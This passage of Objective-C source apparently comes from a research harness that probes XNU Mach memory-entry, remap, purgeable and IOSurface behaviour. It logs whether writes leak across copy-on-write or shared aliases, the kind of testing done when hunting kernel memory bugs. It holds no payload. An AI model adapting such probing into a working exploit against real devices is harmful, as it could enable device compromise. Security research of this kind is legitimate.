            mach_port_destroy(mach_task_self(), memPort);
        }

        [report appendFormat:@"  surfEntry(RO): make=0x%x(sz=%llu) mapCow=0x%x\n",
         mekr, (unsigned long long)entrySz, mkr];
        [report appendFormat:@"  surfEntry(RW): make=0x%x mapCow=0x%x | make(VM_COPY)=0x%x map(copy=0)=0x%x\n",
         rwMekr, rwMkr, cpMekr, cpMapKr];
        [report appendFormat:@"  cpEntryModes: ro(copy=0)=0x%x rw(copy=1)=0x%x | cpRW(make=0x%x,c0=0x%x,c1=0x%x,surf2=0x%02x)\n",
         cpRoKr, cpCowKr, cpRwMekr, cpRwFalseKr, cpRwTrueKr, cpRwTrueSurfPost];
        [report appendFormat:@"  cpRWDetail: c0(surf4=0x%02x sm=%llu ref=%llu) c1(sm=%llu ref=%llu) deferred(surf5=0x%02x read=0x%02x)\n",
         cpRwFalseSurfPost, cpRwFalseSm, cpRwFalseRef, cpRwTrueSm, cpRwTrueRef, cpRwDeferredSurf, cpRwDeferredRead];
        [report appendFormat:@"  vmShareWrite: make=0x%x map=0x%x surf2=0x%02x | remapCow=0x%x surf2=0x%02x zwp=0x%x(b0=0x%02x->0x%02x)\n",
         shMekr, shMapKr, shSurfPost, shCowKr, shCowSurfPost, zwpKr, postDontneedByte, postZwpByte];
        [report appendFormat:@"  surf2Page: me0=0x%x me1Off16k=0x%x mapOff16k=0x%x page1Surf=0x%02x | srProt(RO=0x%x,RW=0x%x)\n",
         p2Me0, p2Me1, p2Map1, p2Page1Surf, srProtRoKr, srProtRwKr];
        [report appendFormat:@"  vmCopy(surf->anon): kr=0x%x byte1=0x%02x\n  aliasMeta: %@\n",
         vcKr, vcByte1, [regDetails componentsJoinedByString:@" "]];
        [report appendFormat:@"  mlock(surf=%d/%d res=%u ref=%u, sr=%d/%d) reuse=(0x%x,0x%x) msync=(%d/%d)\n",
         mlockSurfRc, mlockSurfErr, (unsigned)mlInfo.pages_resident, (unsigned)mlInfo.ref_count,
         mlockSrRc, mlockSrErr, reuseKr, canReuseKr, msyncRc, msyncErr];
        [report appendFormat:@"  oolVirtualCopy(surf): %@\n", oolSummary];
        [report appendFormat:@"  extRemap(copy=1): kr=0x%x(cur=0x%x max=0x%x) regionExt=0x%x(sm=%u ref=%u res=%u prot=0x%x)\n",
         erkr, eCur, eMax, qekr, (unsigned)extInfo.share_mode, (unsigned)extInfo.ref_count,
         (unsigned)extInfo.pages_resident, (unsigned)extInfo.protection];
        [report appendFormat:@"  extRemap(copy=0,SHARE): kr=0x%x(cur=0x%x max=0x%x) byte1_surf=0x%02x (%s) dontneed=0x%x\n",
         srKr, srCur, srMax, srPostSurf,
         (srPostSurf == 0x55) ? "SHARED_ALIAS" : "ISOLATED", dontneedKr];
        [report appendFormat:@"  extWriteTest: pre=0x%02x postRemap=0x%02x postSurf=0x%02x (%s) postSm=%u ref=%u\n",
         preRemapByte, postRemapByte, postSurfByte,
         (postSurfByte == 0x42) ? "COW_ISOLATED" : ((postSurfByte == 0x77) ? "SHARED_MUTATION" : "OTHER"),
         (unsigned)postExtInfo.share_mode, (unsigned)postExtInfo.ref_count];
        [report appendFormat:@"  rwEntryCowWrite: pre=0x%02x postMap=0x%02x postSurf=0x%02x (%s) sm=%u ref=%u\n",
         rwPre, rwPost, rwSurfPost,
         (rwSurfPost == 0x42) ? "COW_ISOLATED" : ((rwSurfPost == 0x88) ? "SHARED_MUTATION" : "OTHER"),
         (unsigned)rwExt.share_mode, (unsigned)rwExt.ref_count];
        [report appendFormat:@"  cpEntryWrite: mapKr=0x%x pre=0x%02x postMap=0x%02x postSurf=0x%02x (%s)\n",
         cpMapKr, cpPre, cpPost, cpSurfPost,
         (cpMapKr != KERN_SUCCESS) ? "NOT_MAPPED" : ((cpSurfPost == 0x42) ? "COW_ISOLATED" : "SHARED_MUTATION")];

        // Connected lifecycle chain: IOSurface + srRemap (SHARE) + shAddr (VM_SHARE) + REUSABLE + mlock/ZWP + Purgeable
        if (srRemap && shAddr) {
            IOSurfaceLock(surf, 0, &lockSeed);
            ((volatile uint8_t *)sBase)[8] = 0xA1;
            IOSurfaceUnlock(surf, 0, &lockSeed);
            uint8_t chPreSr = ((volatile uint8_t *)srRemap)[8];
            uint8_t chPreSh = ((volatile uint8_t *)shAddr)[8];

            kern_return_t chRe = vm_behavior_set(mach_task_self(), srRemap, 16384, VM_BEHAVIOR_REUSABLE);
            vm_region_extended_info_data_t riRe = {0};
            vm_address_t ra = srRemap; vm_size_t rs = 0; mach_msg_type_number_t rc = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riRe, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            uint8_t chMidSr = ((volatile uint8_t *)srRemap)[8];

            kern_return_t chCan = vm_behavior_set(mach_task_self(), srRemap, 16384, VM_BEHAVIOR_CAN_REUSE);
            int chMl = mlock((void *)srRemap, 16384);
            kern_return_t chZwp = vm_behavior_set(mach_task_self(), srRemap, 16384, VM_BEHAVIOR_ZERO_WIRED_PAGES);
            if (chMl == 0) munlock((void *)srRemap, 16384);
            vm_deallocate(mach_task_self(), srRemap, 16384);
            srRemap = 0;

            uint8_t chPostZwpSh = ((volatile uint8_t *)shAddr)[8];
            IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            uint8_t chPostZwpSurf = ((volatile uint8_t *)sBase)[8];
            IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);

            typedef int (*KPMincoreFn)(const void *, size_t, char *);
            KPMincoreFn mcFn = (KPMincoreFn)dlsym(RTLD_DEFAULT, "mincore");

            int pPre = -1, pEmp = -1, pNv = -1;
            kern_return_t pPreKr = vm_purgable_control(mach_task_self(), shAddr, VM_PURGABLE_GET_STATE, &pPre);
            uint32_t chEmpOld = 0, chNvOld = 0;
            kern_return_t chPurgeEmp = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableEmpty, &chEmpOld);
            kern_return_t pEmpKr = vm_purgable_control(mach_task_self(), shAddr, VM_PURGABLE_GET_STATE, &pEmp);
            char mcEmpPreFault = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcEmpPreFault);
            vm_region_extended_info_data_t riEmp = {0};
            ra = shAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riEmp, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            uint8_t chEmpSh = ((volatile uint8_t *)shAddr)[8];
            char mcEmpPostFault = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcEmpPostFault);

            kern_return_t chPurgeNv = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableNonVolatile, &chNvOld);
            kern_return_t pNvKr = vm_purgable_control(mach_task_self(), shAddr, VM_PURGABLE_GET_STATE, &pNv);
            uint8_t chNvSh = ((volatile uint8_t *)shAddr)[8];

            char mcSh = -1, mcSurf = -1;
            if (mcFn) {
                mcFn((const void *)shAddr, 16384, &mcSh);
                mcFn((const void *)sBase, 16384, &mcSurf);
            }
            kern_return_t inhShare = vm_inherit(mach_task_self(), shAddr, 16384, VM_INHERIT_SHARE);
            kern_return_t inhNone = vm_inherit(mach_task_self(), shAddr, 16384, VM_INHERIT_NONE);

            // Test mlock held DURING IOSurfaceSetPurgeable(Empty) + direct vm_purgable_control(SET_STATE)
            int mlHold = mlock((void *)shAddr, 16384);
            ((volatile uint8_t *)shAddr)[9] = 0xB3;
            uint32_t mlPurgeOld = 0;
            kern_return_t mlPurgeKr = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableEmpty, &mlPurgeOld);
            vm_region_extended_info_data_t riMlEmp = {0};
            ra = shAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riMlEmp, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            char mcMlPreFault = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcMlPreFault);
            int pSetEmp = VM_PURGABLE_EMPTY;
            kern_return_t pSetKr = vm_purgable_control(mach_task_self(), shAddr, VM_PURGABLE_SET_STATE, &pSetEmp);
            uint8_t mlReadSh = ((volatile uint8_t *)shAddr)[9];
            if (mlHold == 0) munlock((void *)shAddr, 16384);
            char mcUnl = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcUnl);
            vm_region_extended_info_data_t riUnl = {0};
            ra = shAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riUnl, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            uint32_t mlNvOld = 0;
            kern_return_t mlNvKr = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableNonVolatile, &mlNvOld);
            uint8_t mlUnlB9 = ((volatile uint8_t *)shAddr)[9];

            // Test parent_handle sub-entry on shEntry (plain, MAP_MEM_VM_SHARE, MAP_MEM_VM_COPY) + MAP_MEM_PURGABLE / KERNEL_ONLY / NAMED_CREATE + VM_FLAGS_PURGABLE (0x02)
            memory_object_size_t subSz = 16384;
            mach_port_t subEntry = MACH_PORT_NULL, subShEntry = MACH_PORT_NULL, subCpEntry = MACH_PORT_NULL;
            kern_return_t subKr = makeEntryFn(mach_task_self(), &subSz, 0, VM_PROT_READ | VM_PROT_WRITE, &subEntry, shEntry);
            memory_object_size_t subShSz = 16384;
            kern_return_t subShKr = makeEntryFn(mach_task_self(), &subShSz, 0, VM_PROT_READ | VM_PROT_WRITE | 0x400000, &subShEntry, shEntry);
            memory_object_size_t subCpSz = 16384;
            kern_return_t subCpKr = makeEntryFn(mach_task_self(), &subCpSz, 0, VM_PROT_READ | VM_PROT_WRITE | 0x200000, &subCpEntry, shEntry);
            if (subEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), subEntry);
            if (subShEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), subShEntry);
            if (subCpEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), subCpEntry);
            memory_object_size_t pMemSz = 16384;
            mach_port_t pMemEntry = MACH_PORT_NULL;
            kern_return_t pMemKr = makeEntryFn(mach_task_self(), &pMemSz, (memory_object_offset_t)(uintptr_t)sBase,
                                               VM_PROT_READ | VM_PROT_WRITE | 0x040000 /* MAP_MEM_PURGABLE */, &pMemEntry, MACH_PORT_NULL);
            vm_address_t pMapAddr = 0;
            kern_return_t pMapKr = (pMemEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &pMapAddr, 16384, 0, VM_FLAGS_ANYWHERE, pMemEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            vm_region_extended_info_data_t riPMap = {0};
            int pMapState = -1;
            kern_return_t pMapGetKr = KERN_INVALID_ARGUMENT;
            int pMapSetState = VM_PURGABLE_EMPTY;
            kern_return_t pMapSetKr = KERN_INVALID_ARGUMENT;
            uint8_t pMapB9 = 0;
            int pMapSetVol = VM_PURGABLE_VOLATILE;
            kern_return_t pMapVolKr = KERN_INVALID_ARGUMENT;
            if (pMapKr == KERN_SUCCESS && pMapAddr) {
                ra = pMapAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riPMap, &rc, &ro);
                if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
                pMapGetKr = vm_purgable_control(mach_task_self(), pMapAddr, VM_PURGABLE_GET_STATE, &pMapState);
                pMapSetKr = vm_purgable_control(mach_task_self(), pMapAddr, VM_PURGABLE_SET_STATE, &pMapSetState);
                pMapVolKr = vm_purgable_control(mach_task_self(), pMapAddr, VM_PURGABLE_SET_STATE, &pMapSetVol);
                pMapB9 = ((volatile uint8_t *)pMapAddr)[9];
                vm_deallocate(mach_task_self(), pMapAddr, 16384);
            }
            if (pMemEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pMemEntry);

            memory_object_size_t pShSz = 16384;
            mach_port_t pShEntry = MACH_PORT_NULL;
            kern_return_t pShKr = makeEntryFn(mach_task_self(), &pShSz, (memory_object_offset_t)(uintptr_t)sBase,
                                              VM_PROT_READ | VM_PROT_WRITE | 0x400000 /* MAP_MEM_VM_SHARE */ | 0x040000 /* MAP_MEM_PURGABLE */,
                                              &pShEntry, MACH_PORT_NULL);
            vm_address_t pShAddr = 0;
            kern_return_t pShMapKr = (pShEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &pShAddr, 16384, 0, VM_FLAGS_ANYWHERE, pShEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            vm_region_extended_info_data_t riPSh = {0};
            int pShSt = -1;
            kern_return_t pShGetKr = KERN_INVALID_ARGUMENT, pShVolKr = KERN_INVALID_ARGUMENT;
            int pShVol = VM_PURGABLE_VOLATILE;
            if (pShMapKr == KERN_SUCCESS && pShAddr) {
                ra = pShAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riPSh, &rc, &ro);
                if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
                pShGetKr = vm_purgable_control(mach_task_self(), pShAddr, VM_PURGABLE_GET_STATE, &pShSt);
                pShVolKr = vm_purgable_control(mach_task_self(), pShAddr, VM_PURGABLE_SET_STATE, &pShVol);
                vm_deallocate(mach_task_self(), pShAddr, 16384);
            }
            if (pShEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pShEntry);

            memory_object_size_t pKoSz = 16384;
            mach_port_t pKoEntry = MACH_PORT_NULL;
            kern_return_t pKoKr = makeEntryFn(mach_task_self(), &pKoSz, (memory_object_offset_t)(uintptr_t)sBase,
                                              VM_PROT_READ | VM_PROT_WRITE | 0x004000 /* MAP_MEM_PURGABLE_KERNEL_ONLY */,
                                              &pKoEntry, MACH_PORT_NULL);
            vm_address_t pKoAddr = 0;
            kern_return_t pKoMapKr = (pKoEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &pKoAddr, 16384, 0, VM_FLAGS_ANYWHERE, pKoEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int pKoSt = -1;
            kern_return_t pKoGetKr = KERN_INVALID_ARGUMENT;
            if (pKoMapKr == KERN_SUCCESS && pKoAddr) {
                pKoGetKr = vm_purgable_control(mach_task_self(), pKoAddr, VM_PURGABLE_GET_STATE, &pKoSt);
                vm_deallocate(mach_task_self(), pKoAddr, 16384);
            }
            if (pKoEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pKoEntry);

            vm_address_t anonPurg = 0;
            kern_return_t apKr = vm_allocate(mach_task_self(), &anonPurg, 16384, VM_FLAGS_ANYWHERE | 0x00000002 /* VM_FLAGS_PURGABLE */);
            if (apKr == KERN_SUCCESS && anonPurg) {
                ((volatile uint8_t *)anonPurg)[11] = 0xA9;
            }
            vm_address_t apCow = 0;
            vm_prot_t apCowCur = 0, apCowMax = 0;
            kern_return_t apCowKr = (apKr == KERN_SUCCESS && anonPurg) ?
                vm_remap(mach_task_self(), &apCow, 16384, 0, VM_FLAGS_ANYWHERE, mach_task_self(), anonPurg, TRUE, &apCowCur, &apCowMax, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int apCowGetPre = -1;
            kern_return_t apCowGetPreKr = (apCowKr == KERN_SUCCESS && apCow) ?
                vm_purgable_control(mach_task_self(), apCow, VM_PURGABLE_GET_STATE, &apCowGetPre) : KERN_INVALID_ARGUMENT;
            uint8_t apCowB11Pre = (apCowKr == KERN_SUCCESS && apCow) ? ((volatile uint8_t *)apCow)[11] : 0;

            memory_object_size_t apShSz = 16384;
            mach_port_t apShEntry = MACH_PORT_NULL;
            kern_return_t apShMakeKr = (apKr == KERN_SUCCESS && anonPurg) ?
                makeEntryFn(mach_task_self(), &apShSz, (memory_object_offset_t)(uintptr_t)anonPurg,
                            VM_PROT_READ | VM_PROT_WRITE | 0x400000 /* MAP_MEM_VM_SHARE */, &apShEntry, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
            vm_address_t apShAddr = 0;
            kern_return_t apShMapKr = (apShEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &apShAddr, 16384, 0, VM_FLAGS_ANYWHERE, apShEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int apShGet = -1, apShSet = VM_PURGABLE_EMPTY;
            kern_return_t apShGetKr = (apShMapKr == KERN_SUCCESS && apShAddr) ?
                vm_purgable_control(mach_task_self(), apShAddr, VM_PURGABLE_GET_STATE, &apShGet) : KERN_INVALID_ARGUMENT;
            kern_return_t apShSetKr = (apShMapKr == KERN_SUCCESS && apShAddr) ?
                vm_purgable_control(mach_task_self(), apShAddr, VM_PURGABLE_SET_STATE, &apShSet) : KERN_INVALID_ARGUMENT;

            int apSet = VM_PURGABLE_EMPTY;
            kern_return_t apCtrlKr = (apKr == KERN_SUCCESS && anonPurg) ?
                vm_purgable_control(mach_task_self(), anonPurg, VM_PURGABLE_SET_STATE, &apSet) : KERN_INVALID_ARGUMENT;
            uint8_t apCowB11Post = (apCowKr == KERN_SUCCESS && apCow) ? ((volatile uint8_t *)apCow)[11] : 0;
            int apShPost = -1;
            kern_return_t apShPostKr = (apShMapKr == KERN_SUCCESS && apShAddr) ?
                vm_purgable_control(mach_task_self(), apShAddr, VM_PURGABLE_GET_STATE, &apShPost) : KERN_INVALID_ARGUMENT;
            vm_address_t apRemap = 0;
            vm_prot_t apCur = 0, apMax = 0;
            kern_return_t apRemapKr = (apKr == KERN_SUCCESS && anonPurg) ?
                vm_remap(mach_task_self(), &apRemap, 16384, 0, VM_FLAGS_ANYWHERE, mach_task_self(), anonPurg, FALSE, &apCur, &apMax, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int apRemapState = -1;
            kern_return_t apRemapGetKr = (apRemapKr == KERN_SUCCESS && apRemap) ?
                vm_purgable_control(mach_task_self(), apRemap, VM_PURGABLE_GET_STATE, &apRemapState) : KERN_INVALID_ARGUMENT;
            if (apShAddr) vm_deallocate(mach_task_self(), apShAddr, 16384);
            if (apShEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), apShEntry);
            if (apCow) vm_deallocate(mach_task_self(), apCow, 16384);
            if (apRemap) vm_deallocate(mach_task_self(), apRemap, 16384);
            if (anonPurg) vm_deallocate(mach_task_self(), anonPurg, 16384);

            memory_object_size_t ncSz = 16384;
            mach_port_t ncEntry = MACH_PORT_NULL;
            kern_return_t ncKr = makeEntryFn(mach_task_self(), &ncSz, 0,
                                             VM_PROT_READ | VM_PROT_WRITE | 0x020000 /* MAP_MEM_NAMED_CREATE */ | 0x040000 /* MAP_MEM_PURGABLE */,
                                             &ncEntry, MACH_PORT_NULL);
            vm_address_t ncAddr = 0;
            kern_return_t ncMapKr = (ncEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &ncAddr, 16384, 0, VM_FLAGS_ANYWHERE, ncEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int ncGet = -1, ncSet = VM_PURGABLE_EMPTY;
            kern_return_t ncGetKr = (ncMapKr == KERN_SUCCESS && ncAddr) ?
                vm_purgable_control(mach_task_self(), ncAddr, VM_PURGABLE_GET_STATE, &ncGet) : KERN_INVALID_ARGUMENT;
            if (ncMapKr == KERN_SUCCESS && ncAddr) ((volatile uint8_t *)ncAddr)[0] = 0xB4;
            char ncMcPre = -1, ncMcPost = -1;
            if (mcFn && ncMapKr == KERN_SUCCESS && ncAddr) mcFn((const void *)ncAddr, 16384, &ncMcPre);
            kern_return_t ncSetKr = (ncMapKr == KERN_SUCCESS && ncAddr) ?
                vm_purgable_control(mach_task_self(), ncAddr, VM_PURGABLE_SET_STATE, &ncSet) : KERN_INVALID_ARGUMENT;
            kern_return_t ncReKr = (ncMapKr == KERN_SUCCESS && ncAddr) ?
                vm_behavior_set(mach_task_self(), ncAddr, 16384, VM_BEHAVIOR_REUSABLE) : KERN_INVALID_ARGUMENT;
            if (mcFn && ncMapKr == KERN_SUCCESS && ncAddr) mcFn((const void *)ncAddr, 16384, &ncMcPost);
            uint32_t ncResPost = 0;
            if (ncMapKr == KERN_SUCCESS && ncAddr) {
                vm_address_t nca = ncAddr; vm_size_t ncs = 0; vm_region_extended_info_data_t nci = {0};
                mach_msg_type_number_t ncc = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t nco = MACH_PORT_NULL;
                if (vm_region_64(mach_task_self(), &nca, &ncs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&nci, &ncc, &nco) == KERN_SUCCESS) {
                    ncResPost = nci.pages_resident;
                }
                if (nco != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), nco);
            }
            if (ncAddr) vm_deallocate(mach_task_self(), ncAddr, 16384);
            if (ncEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ncEntry);

            // namedCreate (MAP_MEM_NAMED_CREATE | MAP_MEM_PURGABLE) + MAP_MEM_VM_SHARE alias + mlock + ZWP + munlock
            memory_object_size_t nczSz = 16384;
            mach_port_t nczEntry = MACH_PORT_NULL;
            kern_return_t nczKr = makeEntryFn(mach_task_self(), &nczSz, 0,
                                              VM_PROT_READ | VM_PROT_WRITE | 0x020000 | 0x040000,
                                              &nczEntry, MACH_PORT_NULL);
            vm_address_t nczAddr = 0, nczShAddr = 0;
            mach_port_t nczShEntry = MACH_PORT_NULL;
            kern_return_t nczMapKr = (nczEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &nczAddr, 16384, 0, VM_FLAGS_ANYWHERE, nczEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            if (nczMapKr == KERN_SUCCESS && nczAddr) ((volatile uint8_t *)nczAddr)[0] = 0xE2;
            memory_object_size_t nczShSz = 16384;
            kern_return_t nczShMake = (nczMapKr == KERN_SUCCESS && nczAddr) ?
                makeEntryFn(mach_task_self(), &nczShSz, (memory_object_offset_t)nczAddr,
                            VM_PROT_READ | VM_PROT_WRITE | 0x400000, &nczShEntry, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
            kern_return_t nczShMap = (nczShEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &nczShAddr, 16384, 0, VM_FLAGS_ANYWHERE, nczShEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            int nczMl = (nczMapKr == KERN_SUCCESS && nczAddr) ? mlock((void *)nczAddr, 16384) : -1;
            int nczEmpSt = VM_PURGABLE_EMPTY, nczShSt = -1, nczNvSt = VM_PURGABLE_NONVOLATILE;
            kern_return_t nczEmpKr = (nczMapKr == KERN_SUCCESS && nczAddr) ?
                vm_purgable_control(mach_task_self(), nczAddr, VM_PURGABLE_SET_STATE, &nczEmpSt) : KERN_INVALID_ARGUMENT;
            kern_return_t nczZwpKr = (nczMapKr == KERN_SUCCESS && nczAddr) ?
                vm_behavior_set(mach_task_self(), nczAddr, 16384, VM_BEHAVIOR_ZERO_WIRED_PAGES) : KERN_INVALID_ARGUMENT;
            if (nczMl == 0) munlock((void *)nczAddr, 16384);
            char nczMcPost = -1;
            if (mcFn && nczMapKr == KERN_SUCCESS && nczAddr) mcFn((const void *)nczAddr, 16384, &nczMcPost);
            uint8_t nczB0Post = (nczMapKr == KERN_SUCCESS && nczAddr) ? ((volatile uint8_t *)nczAddr)[0] : 0;
            uint8_t nczShB0 = (nczShMap == KERN_SUCCESS && nczShAddr) ? ((volatile uint8_t *)nczShAddr)[0] : 0;
            kern_return_t nczShGetKr = (nczShMap == KERN_SUCCESS && nczShAddr) ?
                vm_purgable_control(mach_task_self(), nczShAddr, VM_PURGABLE_GET_STATE, &nczShSt) : KERN_INVALID_ARGUMENT;
            kern_return_t nczNvKr = (nczMapKr == KERN_SUCCESS && nczAddr) ?
                vm_purgable_control(mach_task_self(), nczAddr, VM_PURGABLE_SET_STATE, &nczNvSt) : KERN_INVALID_ARGUMENT;
            if (nczShAddr) vm_deallocate(mach_task_self(), nczShAddr, 16384);
            if (nczShEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), nczShEntry);
            if (nczAddr) vm_deallocate(mach_task_self(), nczAddr, 16384);
            if (nczEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), nczEntry);

            // Check munlock + VM_BEHAVIOR_DONTNEED after IOSurfaceSetPurgeable(Empty)
            kern_return_t dnPurgeKr = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableEmpty, NULL);
            kern_return_t dnBehKr = vm_behavior_set(mach_task_self(), shAddr, 16384, VM_BEHAVIOR_DONTNEED);
            char mcPostDn = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcPostDn);
            vm_region_extended_info_data_t riDn = {0};
            ra = shAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riDn, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            uint8_t dnSurfB9 = ((volatile uint8_t *)sBase)[9];
            IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableNonVolatile, NULL);

            // Test mlock + IOSurfaceSetPurgeable(Empty) + VM_BEHAVIOR_ZERO_WIRED_PAGES + munlock + NonVolatile
            ((volatile uint8_t *)shAddr)[10] = 0xD7;
            int zwMl = mlock((void *)shAddr, 16384);
            kern_return_t zwEmp = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableEmpty, NULL);
            kern_return_t zwBeh = vm_behavior_set(mach_task_self(), shAddr, 16384, VM_BEHAVIOR_ZERO_WIRED_PAGES);
            uint8_t zwPreSh = ((volatile uint8_t *)shAddr)[10];
            if (zwMl == 0) munlock((void *)shAddr, 16384);
            char mcZwPost = -1;
            if (mcFn) mcFn((const void *)shAddr, 16384, &mcZwPost);
            vm_region_extended_info_data_t riZw = {0};
            ra = shAddr; rs = 0; rc = VM_REGION_EXTENDED_INFO_COUNT; ro = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ra, &rs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&riZw, &rc, &ro);
            if (ro != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro);
            uint8_t zwPostSh = ((volatile uint8_t *)shAddr)[10];
            kern_return_t zwNv = IOSurfaceSetPurgeable(surf, kIOSurfacePurgeableNonVolatile, NULL);
            uint8_t zwSurfB10 = ((volatile uint8_t *)sBase)[10];

            [report appendFormat:@"  aliasChain: pre=(sr:0x%02x,sh:0x%02x) re=(0x%x,res=%u,sr:0x%02x) can=0x%x ml=%d zwp=0x%x(sh:0x%02x,surf:0x%02x) purgeEmp=(0x%x,res=%u,sh:0x%02x) nv=(0x%x,sh:0x%02x)\n",
             chPreSr, chPreSh, chRe, (unsigned)riRe.pages_resident, chMidSr,
             chCan, chMl, chZwp, chPostZwpSh, chPostZwpSurf,
             chPurgeEmp, (unsigned)riEmp.pages_resident, chEmpSh, chPurgeNv, chNvSh];
            [report appendFormat:@"  purgableState: pre=(0x%x:%d) emp=(0x%x:%d,mcPre=0x%x,mcPost=0x%x) nv=(0x%x:%d) mincore=(sh=0x%x,surf=0x%x) vmInherit=(sh=0x%x,none=0x%x)\n",
             pPreKr, pPre, pEmpKr, pEmp, (unsigned)(uint8_t)mcEmpPreFault, (unsigned)(uint8_t)mcEmpPostFault,
             pNvKr, pNv, (unsigned)(uint8_t)mcSh, (unsigned)(uint8_t)mcSurf, inhShare, inhNone];
            [report appendFormat:@"  mlockPurge: ml=%d purgeKr=0x%x(res=%u,mc=0x%x,b9=0x%02x) setPurge=0x%x | unl(res=%u,mc=0x%x,nvKr=0x%x,old=%u,b9=0x%02x) | dn=(0x%x,0x%x,res=%u,mc=0x%x,sB9=0x%02x) | zwpMl=(ml=%d,emp=0x%x,zwp=0x%x,pre=0x%02x,post=0x%02x,res=%u,mc=0x%x,nv=0x%x,sB10=0x%02x) | parentEntry=(plain=0x%x,sh=0x%x,cp=0x%x)\n",
             mlHold, mlPurgeKr, (unsigned)riMlEmp.pages_resident, (unsigned)(uint8_t)mcMlPreFault, mlReadSh,
